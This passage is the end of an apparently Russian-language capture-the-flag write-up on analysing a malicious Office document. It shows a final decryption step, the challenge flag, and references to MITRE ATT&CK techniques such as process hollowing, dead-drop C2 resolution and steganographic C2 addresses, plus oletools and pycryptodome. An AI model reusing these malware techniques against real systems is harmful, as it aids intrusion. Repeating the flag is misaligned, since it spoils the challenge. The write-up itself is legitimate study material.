[8/8] AES-256-CBC -> PKCS7 ->
FLAG: CTF365{c2_ch@1n_1n_thE_t@sk_@re_1nterEst}
```

## References

- [MITRE ATT&CK T1204.002: User Execution - Malicious File](https://attack.mitre.org/techniques/T1204/002/) - открытие документа как точка входа
- [MITRE ATT&CK T1055.012: Process Hollowing](https://attack.mitre.org/techniques/T1055/012/) - здесь в роли приманки
- [MITRE ATT&CK T1102.001: Dead Drop Resolver](https://attack.mitre.org/techniques/T1102/001/) - C2 через посты на легитимном сайте
- [MITRE ATT&CK T1027.003: Steganography](https://attack.mitre.org/techniques/T1027/003/) - адрес C2 в LSB иконки
- [RFC 8439: ChaCha20 and Poly1305](https://datatracker.ietf.org/doc/html/rfc8439) - базовая раскладка state, от которой здесь отступили
- [oletools / olevba](https://github.com/decalage2/oletools) - извлечение и анализ VBA
- [pycryptodome](https://github.com/Legrandin/pycryptodome) - RC4 и AES из шагов 3 и 10
